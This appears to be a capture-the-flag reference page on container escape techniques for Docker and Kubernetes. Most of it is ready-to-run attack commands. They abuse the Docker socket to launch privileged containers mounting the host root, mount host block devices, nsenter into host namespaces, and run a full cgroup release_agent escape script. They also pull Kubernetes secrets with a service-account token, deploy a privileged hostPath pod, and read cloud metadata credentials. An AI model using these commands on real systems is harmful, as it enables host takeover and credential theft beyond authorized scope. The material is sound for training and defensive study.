# Container Escape

Containers share the host kernel. Escaping means reaching host files, namespaces, credentials, or root processes from inside a container. First determine what kind of container you are in and what is exposed: Docker socket, privileged flags, host mounts, Kubernetes service account, or cloud metadata.

Use these techniques only on authorized targets; many escape payloads can break the challenge host if tested carelessly.

## Identify The Container

```bash
ls -la /.dockerenv /run/.containerenv 2>/dev/null
hostname
cat /proc/1/cgroup
cat /proc/self/mountinfo | head -n 50
cat /proc/self/status | grep -E 'Cap|Seccomp|NoNewPrivs'
capsh --print 2>/dev/null
env | grep -iE 'docker|kube|container|pod'
```

Kubernetes clues:

```bash
ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>/dev/null
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
env | grep -i kubernetes
```

Runtime sockets and host mounts:

```bash
find / -name 'docker.sock' -o -name 'containerd.sock' -o -name 'crio.sock' -o -name 'podman.sock' 2>/dev/null
mount | grep -E 'docker|container|host|/mnt|/media|/var/lib'
ls -la /proc/1/root 2>/dev/null
```

Look for:

```text
/var/run/docker.sock or runtime socket
privileged capabilities (CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_SYS_MODULE, CAP_DAC_READ_SEARCH)
host root filesystem mounted somewhere
host /dev devices exposed
host PID namespace visible (ps shows host processes, /proc/1 is host init)
Kubernetes service account token
writable hostPath mount
cloud metadata reachable
```

## Host Mounts

If a host directory is mounted read-write, you may not need a full escape: read host files directly or write a root-owned config/script the host will execute.

```bash
mount | grep -E 'rw|host|docker|kube'
ls -la /host /mnt /media /var/lib/docker 2>/dev/null
```

Common paths:

```text
/mnt or /host        host root filesystem or challenge directory
/var/lib/docker      Docker data directory (containers, volumes, configs)
/var/log             host logs
/etc/kubernetes      Kubernetes config/credentials
/root/.ssh           host SSH keys (if mounted)
```

If the host root appears mounted at `/mnt/host`:

```bash
ls -la /mnt/host
cat /mnt/host/flag* /mnt/host/root/flag* 2>/dev/null
chroot /mnt/host /bin/sh 2>/dev/null
```

If host `/etc` or `/` is writable, edit a host root account, sudoers, cron job, SSH `authorized_keys`, or systemd unit. Check mount options first:

```bash
grep -E ' /mnt/host | /host ' /proc/mounts
```

`nosuid` blocks SUID binaries in that mount; `noexec` blocks running binaries from it, but `sh`/`python` can still interpret files.

## Docker Socket

If `/var/run/docker.sock` is accessible (check `ls -la` and test with `docker` or `curl`), you are effectively root on the host:

```bash
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh
```

If the Docker CLI is absent, use the HTTP API over the UNIX socket:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/version
curl --unix-socket /var/run/docker.sock http://localhost/images/json
curl --unix-socket /var/run/docker.sock http://localhost/containers/json
```

Create and start a privileged container mounting the host root:

```bash
curl -s --unix-socket /var/run/docker.sock -X POST \
  'http://localhost/containers/create?name=pwn' \
  -H 'Content-Type: application/json' \
  -d '{"Image":"alpine","Cmd":["chroot","/mnt","/bin/sh"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true},"OpenStdin":true,"Tty":true}'

curl -s --unix-socket /var/run/docker.sock -X POST \
  'http://localhost/containers/pwn/start'

docker -H unix:///var/run/docker.sock attach pwn
```

If `alpine` is not present, inspect `/images/json` and use an existing image name. If the CLI is missing, use the Docker API attach endpoint (HTTP upgrade/websocket) or copy a static Docker client into the container.

Other runtime sockets:

```bash
# containerd
ctr -a /var/run/containerd/containerd.sock images ls 2>/dev/null
# CRI-O / Podman
ls -la /var/run/crio/crio.sock /run/podman/podman.sock 2>/dev/null
```

Docker daemon exposed on TCP (often only from the host network or bridge gateway):

```bash
curl -s http://127.0.0.1:2375/version
curl -s http://172.17.0.1:2375/version
docker -H tcp://127.0.0.1:2375 ps
```

## Privileged Container And Device Mounts

Check capabilities and seccomp:

```bash
grep -E 'CapEff|CapBnd|Seccomp|NoNewPrivs' /proc/self/status
capsh --print 2>/dev/null
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}') 2>/dev/null
```

A privileged container typically has most capabilities, no restrictive seccomp, and access to host devices. Check `/dev` and block devices:

```bash
ls -la /dev
lsblk 2>/dev/null
cat /proc/partitions
```

If the host root block device is visible (for example `/dev/sda1`, `/dev/vda1`, `/dev/nvme0n1p1`), mount it and chroot:

```bash
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host 2>/dev/null
mount -o rw /dev/sda1 /mnt/host 2>/dev/null
ls -la /mnt/host
chroot /mnt/host /bin/sh 2>/dev/null
```

If the mount is read-only, try `mount -o remount,rw /mnt/host`. Device names vary; check `mount` inside the host isn't available, so infer from `/proc/mounts`, `/proc/partitions`, or common names (`sda1`, `vda1`, `xvda1`, `nvme0n1p1`).

### Host PID Namespace And nsenter

If `ps auxww` shows host processes or `/proc/1/root` looks like the host filesystem:

```bash
ps auxww | head -n 30
ls -la /proc/1/root
nsenter -t 1 -m -u -i -n -p sh 2>/dev/null
```

`nsenter` needs `CAP_SYS_ADMIN` (and matching host namespaces); if it works, you are in host namespaces and can access host files/processes. You can also access `/proc/1/root/flag*` directly if permissions allow.

## cgroup v1 release_agent

This classic escape works only in privileged containers (CAP_SYS_ADMIN) on hosts using cgroup v1 and a kernel that allows the `release_agent` path. It will not work on cgroup v2-only hosts or patched environments.

Check cgroup mounts:

```bash
mount | grep cgroup
cat /proc/self/cgroup
```

If cgroup v1 is available:

```bash
mkdir -p /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || \
  mount -t cgroup -o memory cgroup /tmp/cgrp 2>/dev/null || \
  mount -t cgroup -o pids cgroup /tmp/cgrp 2>/dev/null

mkdir -p /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent

cat > /cmd <<'EOF'
#!/bin/sh
ps aux > /output
EOF
chmod +x /cmd

sh -c 'echo $$ > /tmp/cgrp/x/cgroup.procs'
sleep 1
cat /output
```

The `release_agent` command runs in the host namespace. Replace the payload with something that copies the flag or creates a reverse shell to your listener; use a path visible from the host and clean up the cgroup afterward.

On privileged hosts with a shared `/proc/sys`, also check whether `/proc/sys/kernel/core_pattern` or `/proc/sys/kernel/modprobe` is writable. Writing a pipe command to `core_pattern` executes on the host when a process crashes, but requires host-level permissions/namespaces and can be disruptive.

## Kubernetes

If a service account token is mounted, test what it can do against the API server:

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
APISERVER=https://kubernetes.default.svc

curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/$NS/pods" | head
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/$NS/secrets" | head
curl -sk -H "Authorization: Bearer $TOKEN" "$APISERVER/api/v1/namespaces/$NS/serviceaccounts" | head
```

If `kubectl` is installed:

```bash
kubectl auth can-i --list
kubectl get pods,secrets,serviceaccounts -n "$NS"
kubectl get pods --all-namespaces
```

High-impact permissions:

```text
list/get secrets in own namespace (leaks tokens, DB creds, flags)
create pods / create pods/exec
create deployments/daemonsets/statefulsets/jobs
create rolebindings/clusterrolebindings
get/list nodes or pods across namespaces
impersonate/update roles
```

If you can create a pod in a namespace, request a privileged pod with the host root mounted:

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: pwn
spec:
  containers:
  - name: pwn
    image: alpine
    command: ["/bin/sh", "-c", "sleep 3600"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host
  volumes:
  - name: host
    hostPath:
      path: /
```

```bash
kubectl apply -f pwn.yaml
kubectl exec -it pwn -- chroot /host /bin/sh
```

If `kubectl` is absent, POST the same pod JSON to:

```text
POST /api/v1/namespaces/NS/pods
Authorization: Bearer $TOKEN
Content-Type: application/json
```

Also check:

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt >/dev/null
env | grep -iE 'KUBERNETES|POD|NODE'
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
```

Kubelet API (`https://NODE:10250/pods`) and etcd (`:2379`) may be reachable from the pod network; test only inside authorized scopes. If a hostPath mount of a node directory, container runtime socket, or `/var/lib/kubelet` is writable, use that path instead of creating a new pod.

## Cloud Metadata

Containers on cloud VMs often can reach the node's metadata service, which may yield instance credentials:

```bash
curl -s --max-time 2 http://169.254.169.254/latest/meta-data/
curl -s --max-time 2 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/
```

See [Metadata / IMDS](../cloud/metadata.md) for AWS/GCP/Azure-specific paths and IMDSv2 token requests. Metadata access is a cloud credential compromise, not always a container escape; treat it according to the challenge goal.

## Kernel And Runtime Escapes

Containers share the host kernel; an unpatched kernel bug can escape from an unprivileged container if the syscall/feature is reachable. Check `uname -a` and compare with known vulnerabilities (Dirty Pipe, OverlayFS, io_uring, nftables, etc.). Kernel exploits can crash the host and often require matching kernel configs, so use them only when misconfiguration paths are closed.

Runtime-specific checks:

```text
Docker/containerd socket exposed
/run/containerd/containerd.sock accessible
/var/lib/docker mounted
/proc/sys writable or host /proc mounted
AppArmor/SELinux disabled or permissive
seccomp unconfined
```

Check `/proc/self/status`:

```bash
grep -E 'Seccomp|NoNewPrivs|CapEff|CapBnd' /proc/self/status
```

`Seccomp: 0` means no seccomp filter; `Seccomp: 2` means filtered. `NoNewPrivs: 0` means `no_new_privs` is not blocking SUID/capability gains inside the container.

## Tools

```text
amicontained        detect container runtime and capabilities
deepce              Docker enumeration and escape helper
CDK                 container penetration toolkit
botb (break out the box)  container escape checks
kubectl/ctr/crictl/docker CLI
nsenter, capsh, unshare
```

## Checklist

1. Identify container runtime, user, capabilities, seccomp, and mounted paths.
2. Check for Docker/containerd sockets and exposed TCP daemon ports.
3. Inspect host mounts for read-write paths; read host files or write host cron/SSH/sudoers entries.
4. Check `/dev`/block devices and mount host root if privileged.
5. Check host PID namespace and `nsenter`.
6. In Kubernetes, inspect service account token permissions and try privileged pod creation if allowed.
7. Test cgroup v1 `release_agent` or host `/proc/sys` paths when privileged.
8. Check cloud metadata as a separate credential path.
9. Use kernel exploits only as a last resort and verify kernel version/config.

## References

- [HackTricks: Docker / Container Escape](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/index.html)
- [HackTricks: Kubernetes](https://book.hacktricks.wiki/en/cloud-security/kubernetes/index.html)
- [PayloadsAllTheThings: Docker](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [Docker Engine API](https://docs.docker.com/reference/api/engine/)
- [Kubernetes API concepts](https://kubernetes.io/docs/reference/using-api/)
- [CDK](https://github.com/cdk-team/CDK)
